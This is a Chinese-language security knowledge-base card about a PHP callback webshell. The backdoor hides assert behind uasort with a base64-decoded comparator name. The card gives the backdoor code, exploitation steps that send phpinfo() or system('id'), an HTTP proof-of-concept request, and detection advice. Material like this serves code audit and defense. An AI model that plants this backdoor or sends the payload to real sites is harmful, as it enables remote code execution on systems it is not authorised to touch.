---
id: web-php-rce-webshell-uasort-comparator-callback
title: PHP 回调型 WebShell：uasort($arr, base64_decode($_REQUEST[e])) 把请求参数解码成排序比较器回调，排序过程自动调用 assert 执行请求里的 PHP 代码
type: scenario
domain: web
path: web/php/rce
technique: uasort-base64-comparator-callback-webshell
tags:
- php
- webshell
- rce
- callback
- uasort
- comparator
- base64
- dynamic-call
- code-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:07:12+08:00'
  notes: 已对照原文源码核对；uasort($arr, base64_decode($e))、array('test', $_REQUEST['POST'])、e=YXNzZXJ0→assert 均与原文一致；比较器实参顺序的不确定性已在卡内说明，置信度 medium 适当
url: /docs/web/php/rce/web-php-rce-webshell-uasort-comparator-callback/
draft: false
kb_aliases:
- uasort 后门
- uasort 比较器回调 webshell
- base64 回调 webshell
- 排序回调 sink
- e=YXNzZXJ0
- comparator callback webshell
- uasort base64_decode
---

## 一句话结论

`$e = $_REQUEST['e']; $arr = array('test', $_REQUEST['POST']); uasort($arr, base64_decode($e));` —— `uasort()` 用“比较器”回调对数组排序时会自动调用第二参数；比较器函数名完全由请求 `e` 经 base64 解码决定（`e=YXNzZXJ0` → `assert`），数组元素里又带着请求可控的 `$_REQUEST['POST']`，排序期间比较器被调用即等价于 `assert($_REQUEST['POST'])`，执行任意 PHP 代码。源码里没有 assert/eval 字面量。

## 原理

- `uasort(array &$array, callable $value_compare_func)`：用用户自定义的比较函数对数组按值排序并保持索引关联；排序期间 PHP 内部会多次调用该比较器。`value_compare_func` 本身就是 sink——传什么函数名就调什么函数。
- 后门第一参 `$arr = array('test', $_REQUEST['POST'])`（其中一个元素是请求可控的代码串），第二参是 `base64_decode($_REQUEST['e'])`：比较器名由请求参数决定，`e=YXNzZXJ0`（base64("assert")）即 `assert`。
- `assert($payload)`（PHP 5/7.0 字符串断言）把字符串当 PHP 代码执行 → 即原文归纳的 `base64_decode($_REQUEST['e'])$_REQUEST['POST'];` 一处代码执行。
- 分析要点（溯源场景）：源码看不到 `assert`/`eval`，只有 `uasort` + `base64_decode($_REQUEST[e])`；看排序/回调函数的第二参数是否来自请求、数组元素里是否含请求参数，就能还原连接方式：`e` 传 base64 后的函数名，`POST` 传代码。
- 版本/细节：字符串 assert 仅 PHP 5/7.0 有效（7.1 起禁动态字符串断言）；比较器在排序中被多次调用，实参顺序由排序实现决定（原文按其能执行为 assert 代码执行来写；若目标 PHP 版本或实参顺序导致 assert 未直接取到代码，可改传别的单参函数名）。

## 触发条件

- 目标站点存在类似后门：`uasort($arr, base64_decode($_REQUEST['e']))` 或其它排序/回调函数第二参数来自请求参数。
- 数组元素中含请求可控的代码串（`$_REQUEST['POST']` 等）。
- PHP 5/7.0（assert 字符串求值可用），或 `e` 换成其它可用的单参函数。

## 利用步骤

1. 读源码：确认 `uasort` 的第二参数为 `base64_decode($_REQUEST['e'])`、数组元素含 `$_REQUEST['POST']`。
2. 计算 base64：`assert` → `YXNzZXJ0`。
3. 请求 `?e=YXNzZXJ0`，并传 `POST=phpinfo();`（或 `system('id');`）。
4. 查看响应；菜刀连接地址带 `e=YXNzZXJ0`、密码 POST。

## PoC

```http
POST /random_int.php?e=YXNzZXJ0 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

POST=phpinfo();
```

（`YXNzZXJ0` = base64("assert")；仅 PHP 5/7.0 有效。）

## 变体与关联

- 同族“请求参数当 callable”的回调型 webshell：`web-php-rce-webshell-array-filter-base64-callback-params`（array_filter + base64_decode 回调）、`web-php-rce-variable-function-array-map-request-callback-base64-backdoor`（变量函数 + array_map）、`web-php-rce-webshell-obscure-callback-uintersect`（array_uintersect_uassoc 比较器直接作 sink）。
- 同类 sink：usort/uksort/usort 等排序函数、array_filter/array_map/array_walk 等带 callable 形参的数组函数；共同点是第二参数（callable）来自请求即可控。
- eval 不能作回调；assert 字符串参数自 PHP 7.1 起被禁（`web-php-rce-webshell-eval-assert-variable-function-version`）。

## 检测与防御

- 静态查杀：排序/数组函数（uasort/usort/array_filter/array_map/array_walk…）的第二参数为 `base64_decode(...)` 或请求变量的写法。
- 升级 PHP 7.1+ 禁字符串 assert（只能缓解 assert 写法）；同时修掉上传/写文件等入侵入口，做 Web 目录文件完整性监控。
- 日志/流量中检索 `e=YXNzZXJ0`、`e=c3lzdGVt` 等 base64 函数名参数模式。
